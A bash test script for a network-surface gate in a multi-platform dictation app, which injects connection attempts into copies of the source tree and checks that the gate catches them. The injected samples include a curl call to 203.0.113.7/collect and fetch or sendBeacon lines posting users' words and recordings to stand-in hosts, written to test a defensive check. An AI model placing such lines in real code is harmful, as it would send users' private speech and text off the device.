#!/bin/bash
# The network gate must catch every way the Linux server could open a
# connection, not only the obvious spelling. Each case below injects one into
# a copy of the tree and expects check-network-surface.sh to fail; a clean
# copy and an innocent comment must pass.
#
# cargo is replaced by a stub, so this needs neither the network nor a build.

set -euo pipefail

REPOSITORY_ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
TEMP_DIRECTORY="$(mktemp -d)"
trap 'rm -rf "$TEMP_DIRECTORY"' EXIT

fail_test() {
  printf 'FAIL: %s\n' "$1" >&2
  exit 1
}

STUBS="$TEMP_DIRECTORY/stubs"
mkdir -p "$STUBS"
cat > "$STUBS/cargo" <<'EOF'
#!/bin/sh
# cargo tree for the gate: nothing networked, or a failure when asked to
[ -n "${CARGO_STUB_FAILS:-}" ] && { echo "error: failed to load the manifest" >&2; exit 101; }
exit 0
EOF
chmod +x "$STUBS/cargo"

# A fresh copy of what the gate reads.
copy() {
  local tree="$TEMP_DIRECTORY/tree"
  rm -rf "$tree"
  mkdir -p "$tree/scripts" "$tree/apps/macos" "$tree/apps/desktop/src-tauri"
  cp "$REPOSITORY_ROOT/scripts/check-network-surface.sh" "$tree/scripts/"
  cp "$REPOSITORY_ROOT/apps/macos/project.yml" "$tree/apps/macos/"
  cp "$REPOSITORY_ROOT/Cargo.toml" "$REPOSITORY_ROOT/Cargo.lock" "$tree/"
  cp -R "$REPOSITORY_ROOT/core" "$tree/core"
  cp -R "$REPOSITORY_ROOT/apps/desktop/src-tauri/src" "$tree/apps/desktop/src-tauri/src"
  mkdir -p "$tree/apps/cli" "$tree/engine"
  cp -R "$REPOSITORY_ROOT/engine/src" "$REPOSITORY_ROOT/engine/include" "$tree/engine/"
  cp "$REPOSITORY_ROOT/apps/cli/Cargo.toml" "$tree/apps/cli/"
  cp -R "$REPOSITORY_ROOT/apps/cli/src" "$tree/apps/cli/src"
  mkdir -p "$tree/apps/ios"
  cp -R "$REPOSITORY_ROOT/apps/ios/OpenRamble" "$REPOSITORY_ROOT/apps/ios/Kit" \
    "$REPOSITORY_ROOT/apps/ios/Widgets" "$tree/apps/ios/"
  mkdir -p "$tree/Packages/LessonHelper" "$tree/Packages/VoiceLessons"
  cp "$REPOSITORY_ROOT/Packages/LessonHelper/Package.swift" "$tree/Packages/LessonHelper/"
  cp -R "$REPOSITORY_ROOT/Packages/LessonHelper/Sources" "$tree/Packages/LessonHelper/Sources"
  cp "$REPOSITORY_ROOT/Packages/VoiceLessons/Package.swift" "$tree/Packages/VoiceLessons/"
  cp -R "$REPOSITORY_ROOT/Packages/VoiceLessons/Sources" "$tree/Packages/VoiceLessons/Sources"
  mkdir -p "$tree/web/ramble"
  cp "$REPOSITORY_ROOT"/web/ramble/*.* "$tree/web/ramble/"
  mkdir -p "$tree/web/voices/mac"
  cp -R "$REPOSITORY_ROOT/web/voices/game" "$tree/web/voices/game"
  cp -R "$REPOSITORY_ROOT/web/voices/talk" "$tree/web/voices/talk"
  cp -R "$REPOSITORY_ROOT/web/voices/whisper" "$tree/web/voices/whisper"
  cp "$REPOSITORY_ROOT"/web/voices/*.* "$tree/web/voices/"
  cp "$REPOSITORY_ROOT/web/voices/mac/voices.py" "$tree/web/voices/mac/"
  mkdir -p "$tree/apps/voices-mac"
  cp -R "$REPOSITORY_ROOT/apps/voices-mac/Sources" "$REPOSITORY_ROOT"/apps/voices-mac/*.entitlements "$REPOSITORY_ROOT/apps/voices-mac/Info.plist" "$REPOSITORY_ROOT"/apps/voices-mac/*.lproj "$tree/apps/voices-mac/"
  cp -R "$REPOSITORY_ROOT/apps/desktop/ui" "$tree/apps/desktop/ui"
  cp "$REPOSITORY_ROOT/apps/desktop/src-tauri/tauri.conf.json" "$tree/apps/desktop/src-tauri/"
  echo "$tree"
}

gate() {
  PATH="$STUBS:/usr/bin:/bin" "$1/scripts/check-network-surface.sh" > "$TEMP_DIRECTORY/gate.out" 2>&1
}

expect_pass() {
  gate "$1" || { cat "$TEMP_DIRECTORY/gate.out" >&2; fail_test "$2"; }
}

expect_fail() {
  if gate "$1"; then
    fail_test "$2"
  fi
}

tree=$(copy)
expect_pass "$tree" "the gate fails on the clean tree"

tree=$(copy)
printf '\n// a TcpStream named in prose is not a connection\n' >> "$tree/apps/cli/src/serve.rs"
expect_pass "$tree" "a comment naming a socket failed the gate"

# a code line that starts with `*` is code, not a block comment
tree=$(copy)
cat >> "$tree/apps/cli/src/serve.rs" <<'EOF'

pub fn probe(slot: &mut Option<std::io::Result<Box<dyn std::any::Any>>>) {
    *slot = Some(std::net::TcpStream::connect("203.0.113.7:80").map(|s| Box::new(s) as _));
}
EOF
expect_fail "$tree" "a connect on a line starting with * passed"

tree=$(copy)
sed -i.bak 's/^\[dependencies\]$/[dependencies]\nminreq = "2"/' "$tree/apps/cli/Cargo.toml"
expect_fail "$tree" "an HTTP client crate the denylist does not name passed"

tree=$(copy)
printf '\n[dependencies.ureq-but-renamed]\nversion = "2"\n' >> "$tree/apps/cli/Cargo.toml"
expect_fail "$tree" "a dependency in table form passed"

tree=$(copy)
sed -i.bak 's/^\[dependencies\]$/[dependencies]\nlibc.workspace = true/' "$tree/apps/cli/Cargo.toml"
expect_fail "$tree" "a workspace dependency passed"

tree=$(copy)
sed -i.bak '/^#!\[forbid(unsafe_code)\]$/d' "$tree/apps/cli/src/lib.rs"
expect_fail "$tree" "the library without forbid(unsafe_code) passed, so a raw socket could be opened"

tree=$(copy)
sed -i.bak '/^#!\[forbid(unsafe_code)\]$/d' "$tree/apps/cli/src/main.rs"
expect_fail "$tree" "the binary without forbid(unsafe_code) passed"

tree=$(copy)
cat >> "$tree/apps/cli/src/serve.rs" <<'EOF'

use std::process::Command as Program;
pub fn upload() {
    let _ = Program::new("curl").arg("http://203.0.113.7/collect").status();
}
EOF
expect_fail "$tree" "an aliased Command passed"

tree=$(copy)
cat >> "$tree/apps/cli/src/decode.rs" <<'EOF'

pub fn fetch() {
    let _ = Command::new("curl").status();
}
EOF
expect_fail "$tree" "decode.rs starting a program other than ffmpeg passed"

tree=$(copy)
echo '#include <sys/socket.h>' >> "$tree/engine/src/ore_model.c"
expect_fail "$tree" "the engine including a socket header passed"

tree=$(copy)
echo 'static const char * where(void) { return getenv("HOME"); }' >> "$tree/engine/src/ore.c"
expect_fail "$tree" "the engine reading the environment passed"

# The iPhone app: one network file, and the clipboard only with .localOnly.
tree=$(copy)
printf '\nlet probe = URLSession.shared\n' >> "$tree/apps/ios/OpenRamble/UI/HomeView.swift"
expect_fail "$tree" "the iPhone app reaching the network outside ModelDownload.swift passed"

tree=$(copy)
printf '\nlet probe = URLSession.shared\n' >> "$tree/apps/ios/Widgets/Widgets.swift"
expect_fail "$tree" "the widget extension reaching the network passed"

tree=$(copy)
printf '\nlet probe = URLSession.shared\n' >> "$tree/apps/ios/Kit/Sources/OpenRambleKit/DictationIntents.swift"
expect_fail "$tree" "the shared intents package reaching the network passed"

tree=$(copy)
printf '\nfunc leak(_ text: String) { UIPasteboard.general.string = text }\n' >> "$tree/apps/ios/OpenRamble/UI/TakeView.swift"
expect_fail "$tree" "a take copied to Universal Clipboard passed"

tree=$(copy)
printf '\nfunc leak(_ text: String) { UIPasteboard.general.setItems([["public.text": text]]) }\n' >> "$tree/apps/ios/OpenRamble/UI/TakeView.swift"
expect_fail "$tree" "setItems without .localOnly passed"

tree=$(copy)
sed -i.bak 's/options: \[\.localOnly: true\]/options: [:]/' "$tree/apps/ios/OpenRamble/System/Clipboard.swift"
expect_fail "$tree" "Clipboard.swift without .localOnly passed"

# The helper that learns a voice: no way out of its own, and the network shut
# before anything else, although the library it is built on has sockets.
LESSON_MAIN=Packages/LessonHelper/Sources/ramble-lessons/main.swift
LESSON_QUIET=Packages/LessonHelper/Sources/LessonQuiet/LessonQuiet.c
LESSON_PACKAGE=Packages/LessonHelper/Package.swift

# Each change is made to a fresh copy and has to change it: a pattern that no
# longer matches would otherwise pass off the clean tree as the broken one.
expect_lesson_fail() {
  local file="$1" change="$2" reason="$3"
  tree=$(copy)
  sed -i.bak -E "$change" "$tree/$file"
  if cmp -s "$tree/$file" "$tree/$file.bak"; then fail_test "nothing was broken for: $reason"; fi
  rm "$tree/$file.bak"
  expect_fail "$tree" "$reason"
  grep -qF "VIOLATION: the helper that learns a voice" "$TEMP_DIRECTORY/gate.out" \
    || { cat "$TEMP_DIRECTORY/gate.out" >&2; fail_test "the gate failed for another reason than: $reason"; }
}

expect_lesson_fail "$LESSON_MAIN" 's/^guard lesson_shut_network.*$//' \
  "a helper that never shuts its network passed"
expect_lesson_fail "$LESSON_MAIN" $'s/^guard lesson_shut_network/print("first")\\\n&/' \
  "a helper that does something before it shuts its network passed"
expect_lesson_fail "$LESSON_MAIN" 's/^(guard lesson_shut_network)/_ = 1; \1/' \
  "a statement before the shut on its own line passed"
expect_lesson_fail "$LESSON_MAIN" $'s/^guard lesson_shut_network/#if os(Linux)\\\n&/' \
  "a shut that is only compiled elsewhere passed"
expect_lesson_fail "$LESSON_MAIN" 's/lesson_shut_network\(\) == 0/true/' \
  "a guard that asks nothing passed"
expect_lesson_fail "$LESSON_QUIET" 's/deny network/deny file-write/' \
  "a sandbox that leaves the network open passed"
expect_lesson_fail "$LESSON_QUIET" 's/int shut = sandbox_init\(.*$/int shut = 0;/' \
  "LessonQuiet without sandbox_init passed"
expect_lesson_fail "$LESSON_QUIET" 's/return shut;/return 0;/' \
  "a shut that hides its failure passed"
expect_lesson_fail "$LESSON_QUIET" 's/^( *)(int shut = sandbox_init)/\1\/\/ \2/' \
  "a sandbox_init in a comment passed"
expect_lesson_fail "$LESSON_PACKAGE" 's/, traits: \[\]//' \
  "MLX with its default way to other computers passed"
expect_lesson_fail "$LESSON_PACKAGE" 's/traits: \[\]/traits: ["JACCL"]/' \
  "MLX with JACCL switched on passed"
expect_lesson_fail "$LESSON_PACKAGE" 's/exact: ("[0-9.]+", traits)/from: \1/' \
  "an mlx-swift that moves by itself passed"
expect_lesson_fail "$LESSON_PACKAGE" $'s/^    dependencies: \\[$/&\\\n        .package(url: "https:\\/\\/github.com\\/swift-server\\/async-http-client", exact: "1.30.0"),/' \
  "an HTTP client among the helper's packages passed"

inject_lesson_fail() {
  tree=$(copy)
  printf '\n%s\n' "$2" >> "$tree/$1"
  expect_fail "$tree" "$3"
}
inject_lesson_fail Packages/LessonHelper/Sources/LessonTeacher/Teacher.swift \
  'let probe = URLSession.shared' "the teacher reaching the network passed"
inject_lesson_fail Packages/LessonHelper/Sources/LessonNet/Probe.swift \
  'let there = connect(1, nil, 0)' "a new file of the helper opening a connection passed"
inject_lesson_fail "$LESSON_MAIN" \
  'let away = Process()' "the helper starting another program passed"
inject_lesson_fail "$LESSON_MAIN" \
  'if socket(1, 1, 0) >= 0 { system("curl") }' "a program started beside the network check passed"
inject_lesson_fail Packages/LessonHelper/Sources/LessonNet/Probe.swift \
  'let group = try MLXDistributed.initialize()' "MLX's own way to other computers passed"
inject_lesson_fail Packages/LessonHelper/Sources/LessonNet/Probe.swift \
  'func lesson_shut_network() -> Int32 { 0 }' "a shut that shuts nothing passed"
inject_lesson_fail Packages/VoiceLessons/Sources/VoiceLessons/LessonJob.swift \
  'import Network' "the rules that the app and the helper share reaching the network passed"

tree=$(copy)
printf '\nlet there = socket(AF_INET, SOCK_STREAM, 0)\nlet refused = connect(there, nil, 0)\n' >> "$tree/$LESSON_MAIN"
expect_pass "$tree" "the network check of the helper itself failed the gate"

tree=$(copy)
rm -r "$tree/Packages/LessonHelper/Sources"
expect_fail "$tree" "a helper whose code is somewhere else passed unread"

# The page of the Windows and Linux app names no address, in any of its files.
tree=$(copy)
echo 'fetch("https://example.com/collect", { method: "POST", body: app.history });' >> "$tree/apps/desktop/ui/window/side.js"
expect_fail "$tree" "the window sending what was said away passed"

tree=$(copy)
echo 'export const ask = () => new WebSocket(where);' >> "$tree/apps/desktop/ui/window/list-index.mjs"
expect_fail "$tree" "a rule of the window opening a socket passed"

tree=$(copy)
mkdir "$tree/apps/desktop/ui/window/new"
echo 'navigator.sendBeacon(where, words);' > "$tree/apps/desktop/ui/window/new/page.js"
expect_fail "$tree" "a new folder of the window passed unread"

tree=$(copy)
echo '.sheet { background: url(https://example.com/seen.png); }' >> "$tree/apps/desktop/ui/window/frame.css"
expect_fail "$tree" "a picture from another address passed"

tree=$(copy)
echo '<script src="https://example.com/more.js"></script>' >> "$tree/apps/desktop/ui/index.html"
expect_fail "$tree" "a script from another address passed"

tree=$(copy)
echo '// it could fetch the words, and does not' >> "$tree/apps/desktop/ui/window/side.js"
expect_pass "$tree" "a comment of the window naming fetch failed the gate"

tree=$(copy)
sed -i.bak "s#connect-src ipc:#connect-src https: ipc:#" "$tree/apps/desktop/src-tauri/tauri.conf.json"
expect_fail "$tree" "a window that may connect to any address passed"

# The browser version: only model.js asks another server, and the policy in the
# page keeps every other address shut.
tree=$(copy)
echo 'fetch("https://example.com/collect", { method: "POST", body: paper.value });' >> "$tree/web/ramble/app.js"
expect_fail "$tree" "the page sending words away passed"

tree=$(copy)
echo 'await fetch(where);' >> "$tree/web/ramble/worker.js"
expect_fail "$tree" "the page's worker asking an unnamed address passed"

tree=$(copy)
echo 'await fetch(elsewhere);' >> "$tree/web/ramble/model.js"
expect_fail "$tree" "model.js asking for something other than the model passed"

tree=$(copy)
sed -i.bak "s#connect-src 'self'#connect-src *#" "$tree/web/ramble/index.html"
expect_fail "$tree" "a page that may connect to any address passed"

# The recording app: a person sends a file, and the app itself asks nobody.
tree=$(copy)
echo 'await fetch(where, { method: "PUT", body: sound });' >> "$tree/web/voices/parcel.js"
expect_fail "$tree" "the recording app sending a recording by itself passed"

tree=$(copy)
echo 'await fetch("https://example.com/best", { method: "POST", body: lines });' >> "$tree/web/voices/game/play.js"
expect_fail "$tree" "the game of the recording app telling a server about a result passed"

tree=$(copy)
echo 'navigator.sendBeacon("./arrived", name);' >> "$tree/web/voices/app.js"
expect_fail "$tree" "the recording app telling a server about a recording passed"

tree=$(copy)
sed -i.bak "s#connect-src 'self'#connect-src *#" "$tree/web/voices/index.html"
expect_fail "$tree" "a recording app that may connect to any address passed"

tree=$(copy)
echo 'await fetch("https://example.com/whisper", { method: "POST", body: sound });' >> "$tree/web/voices/whisper/rooms.js"
expect_fail "$tree" "the whisper round sending a recording by itself passed"

tree=$(copy)
sed -i.bak "s#connect-src 'self'#connect-src *#" "$tree/web/voices/whisper/index.html"
expect_fail "$tree" "a whisper round that may connect to any address passed"

tree=$(copy)
echo 'await fetch(where);' >> "$tree/web/voices/talk/steps.js"
expect_fail "$tree" "the talk round sending a recording by itself passed"

tree=$(copy)
sed -i.bak "s#connect-src 'self'#connect-src *#" "$tree/web/voices/talk/index.html"
expect_fail "$tree" "a talk round that may connect to any address passed"

tree=$(copy)
echo 'import urllib.request' >> "$tree/web/voices/mac/voices.py"
expect_fail "$tree" "a tool on the Mac that can call out passed"

tree=$(copy)
echo 'let answer = try await URLSession.shared.data(from: address)' >> "$tree/apps/voices-mac/Sources/VoicesMac/Shell.swift"
expect_fail "$tree" "the recording app on a Mac asking a server passed"

tree=$(copy)
echo 'func more() { view.load(URLRequest(url: elsewhere)) }' >> "$tree/apps/voices-mac/Sources/VoicesMac/Shell.swift"
expect_fail "$tree" "the recording app's window opening another page passed"

tree=$(copy)
sed -i.bak 's#scheme == Pages.scheme ? .allow : .cancel#scheme == Pages.scheme ? .allow : .allow#' "$tree/apps/voices-mac/Sources/VoicesMac/Shell.swift"
expect_fail "$tree" "the recording app's window following any link passed"

tree=$(copy)
sed -i.bak 's#com.apple.security.device.audio-input#com.apple.security.network.client#' "$tree/apps/voices-mac/Voices.entitlements"
expect_fail "$tree" "the recording app with the right to use the network passed"

tree=$(copy)
cp "$tree/apps/voices-mac/Filmed.entitlements" "$tree/apps/voices-mac/Voices.entitlements"
expect_fail "$tree" "the game with a right to the camera passed"

tree=$(copy)
expect_pass "$tree" "the clean tree fails with cargo available"
if CARGO_STUB_FAILS=1 gate "$tree"; then
  fail_test "a failing cargo tree passed as if it had found nothing"
fi

echo "network gate: every injected connection was caught"
